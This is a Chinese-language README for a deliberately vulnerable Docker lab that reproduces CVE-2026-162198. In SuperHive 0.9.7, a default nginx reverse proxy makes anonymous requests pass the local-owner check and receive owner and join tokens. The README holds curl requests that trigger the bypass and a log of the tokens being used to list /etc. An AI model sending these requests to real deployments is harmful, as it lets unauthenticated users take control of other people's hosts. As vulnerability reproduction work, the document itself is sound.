# SuperHive 0.9.7 漏洞复现环境（CVE-2026-162198）

本目录是 **SuperHive 0.9.7**（官方 npm 发布包 `superhive@0.9.7`，对应 git tag `v0.9.7`）的漏洞复现交付：
镜像里运行原版 SuperHive Server（端口 8787），前面按官方「公网」建议放一个 **stock nginx 反向代理**
（端口 8080，`proxy_pass http://127.0.0.1:8787;`，不添加 `X-Forwarded-*` 头），用于复现
**CVE-2026-162198**：`isLocal` 本地访问判断可被这种默认反向代理伪造，匿名远程请求被当成「本机房主」，
拿到 `ownerToken` 与 `joinToken`。

> 本镜像**故意**保留了默认反代配置，只用于本地漏洞复现/教学/检测验证，**严禁**放到公网或不可信网络。

## 1. 交付物

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约：镜像 digest、外部 tar 的 sha256/字节数、瘦身审计、CVE 条目 |
| `REPORT-CVE-2026-162198.md` | 复现报告（前置条件、边界、判定依据、对照） |
| `poc/cve-2026-162198.py` | 单文件 PoC（`python3` 直接运行，需 `REPRO_NONCE` 才带证据头） |
| `evidence/CVE-2026-162198.pcap` | 120 帧真实抓包（sha256 见 `evidence/SHA256SUMS`） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和与抓包溯源 |
| 外部 tar | 在交付目录之外（`/home/wsl/chat/docker_tar/superhive_0.9.7_w019.tar`），不在本目录内 |

外部 tar 校验（以 `MANIFEST.json` 的 `tar_sha256`/`tar_bytes` 为准）：

- 文件：`/home/wsl/chat/docker_tar/superhive_0.9.7_w019.tar`
- sha256：`34481d5fc0bb725ed5d5473a25672ace6c232fa4d436f1584911a525cf1ab8dc`
- 字节数：`378483200`

```bash
sha256sum /home/wsl/chat/docker_tar/superhive_0.9.7_w019.tar   # 应与上面一致
docker load -i /home/wsl/chat/docker_tar/superhive_0.9.7_w019.tar
```

## 2. 镜像与瘦身

- 镜像 tag：`superhive:0.9.7`（另有同 ID 的前缀 tag，`docker images` 可见）
- 镜像 digest：`sha256:98504b714272091477096cc9c8075a273dcde1cb9bbb13696165fcc27e106c96`
- role：`repro`
- 瘦身审计（`MANIFEST.json` 的 `image.slimming`）：`profile=repro-rebuild`，
  before 634496754 字节 → after 364510245 字节（约 -42.5%）；
  methods：`multi-stage-build`、`drop-build-toolchain-python-make-g++`、
  `apt-no-install-recommends-same-layer-clean`、`npm-cache-clean-single-layer`、`nginx-light-runtime-only`
- 镜像内组件：`node:22-bookworm-slim`（Node v22.24.0）、官方 npm 包 `superhive@0.9.7`、
  `nginx-light`（nginx 1.22.1，stock `proxy_pass` 配置）。

## 3. 启动

```bash
# 推荐（固定端口便于直接跑 PoC；只绑定宿主 127.0.0.1）
docker run -d --name superhive-repro \
  -p 127.0.0.1:18080:8080 \
  -p 127.0.0.1:18787:8787 \
  superhive:0.9.7

# 或者用随机端口（注意：-P 每次重建端口都变，用 docker port 现查）
docker run -itdP --name superhive-repro superhive:0.9.7
docker port superhive-repro
```

- 容器内端口：`8080` = nginx 反向代理入口（对外入口）；`8787` = SuperHive Server（内部端口；宿主映射它仅用于 PoC 的对照组）。
- 启动后日志可见 `SuperHive is ready`、`Set the owner password (one-time link): ...`（首次启动默认没有房主密码）。
- 数据目录：`/data/hive.sqlite`（容器内）。
- 可覆盖环境变量：`HIVE_HOST`（默认 `0.0.0.0`）、`HIVE_PORT`（默认 `8787`）、`HIVE_DATABASE`（默认 `/data/hive.sqlite`）、`HIVE_STATIC_DIR`、`HIVE_NEARBY`（镜像默认 `0`，关闭局域网 mDNS 广播）。
- **默认凭据**：无（首次启动没有账号/口令，也没有设置房主密码；房主身份完全由「是否被判定为本机」决定——这正是漏洞所在）。
  如需要，可在启动时用 `HIVE_OWNER_PASSWORD` 预置房主密码（不影响本漏洞复现）。

## 4. 一键验证

```bash
# 漏洞触发（经 nginx 反代，匿名）：应返回 enabled=true, mode=local 与 ownerToken
curl -sS --noproxy '*' http://127.0.0.1:18080/api/local/session
# 总令牌（匿名经反代）：应含 joinToken
curl -sS --noproxy '*' http://127.0.0.1:18080/api/meta
# 对照（直连 Server，非本机）：应 enabled=false 且无 ownerToken
curl -sS --noproxy '*' http://127.0.0.1:18787/api/local/session
# 对照（经 nginx 但带 X-Forwarded-For）：应 enabled=false（error.local.proxied）
curl -sS --noproxy '*' -H 'X-Forwarded-For: 203.0.113.10' http://127.0.0.1:18080/api/local/session
```

完整 PoC（带抓包校验，在交付目录内跑）：

```bash
bash /home/wsl/yixuan_skills/vul/kit/scripts/repro-verify.sh \
  poc/cve-2026-162198.py --target http://127.0.0.1:18080 --cve CVE-2026-162198 \
  --project . --capture-filter "tcp port 18080 or tcp port 18787" --iface lo \
  --max-secs 120 --update-manifest
```

注意：PoC 默认把 `http://127.0.0.1:18787` 当作直连对照组地址（可用 `--direct` 或环境变量 `REPRO_DIRECT_URL` 覆盖）；
如用 `-P` 随机端口，需把 8080 与 8787 两个映射端口分别传给 `--target` 与 `--direct`。

## 5. 已知现象

- 首次启动日志里有「Anonymous usage statistics are on」（匿名使用统计默认开）；不影响功能。
- 启动日志里的 `Share URL: http://<容器IP>:8787` 是容器内视角地址，外部请访问映射到 8080 的地址。
- 容器内 `startServices()` 会初始化本机 Agent supervisor（官方 npm 包自带 `dist/cli.js`）；镜像未安装任何 Agent CLI，`/api/local/agents` 可能为空列表，符合预期。
- 宿主机 `dumpcap -i any` 在本机抓不到 loopback 流量，抓包请用 `--iface lo`（见报告 §4）。
- 若反代配置了 `X-Forwarded-For`/`X-Real-IP`/`Forwarded` 头或把 `Host` 设成公网域名，漏洞不会触发（校验会拒绝）——这是设计对照，不是镜像故障。

## 6. 安全声明

- 本镜像**故意**运行一个受影响的、无认证保护的 SuperHive 0.9.7 + stock nginx 反向代理，任何能访问 8080 的人都能拿到房主令牌并操作 Server 主机上的 `/api/local/*`（列目录、起 Agent、开终端等）。
- 默认无口令/无认证，**严禁**暴露到公网、内网共享网段或任何不可信网络；仅限本机 `127.0.0.1` 或隔离实验网络使用。
- 用完请 `docker rm -f superhive-repro`。

## 7. 边界（这个环境不展示什么）

- 只复现受影响版本 0.9.7；未包含 0.9.8+（上游修复 PR #47）回归环境。
- 只在 HTTP 反代场景（stock nginx、无 forwarded 头）验证；未覆盖 HTTPS/WSS 终止、frp/ssh 隧道等其他「不添加转发头」形态，也未实测 WebSocket 与 Agent 启动等写操作。
- 未验证公网侧真实远程攻击，全部在宿主机 loopback + Docker 端口映射内完成。

## 8. 状态表

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162198 | PASS | 120 | evidence/CVE-2026-162198.pcap | poc/cve-2026-162198.py | REPORT-CVE-2026-162198.md | stock nginx proxy_pass (no X-Forwarded-*) -> anonymous GET /api/local/session enabled=true mode=local ownerToken(len=64); GET /api/meta joinToken(len=32); X-Hive-Owner -> /api/local/owner-token ok + /api/local/directories?path=/etc lists 31 entries (nginx,dpkg,systemd); controls: direct notThisComputer, XFF proxied, no-owner-token 401, ownerToken-direct 403, /api/access with joinToken role=owner |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
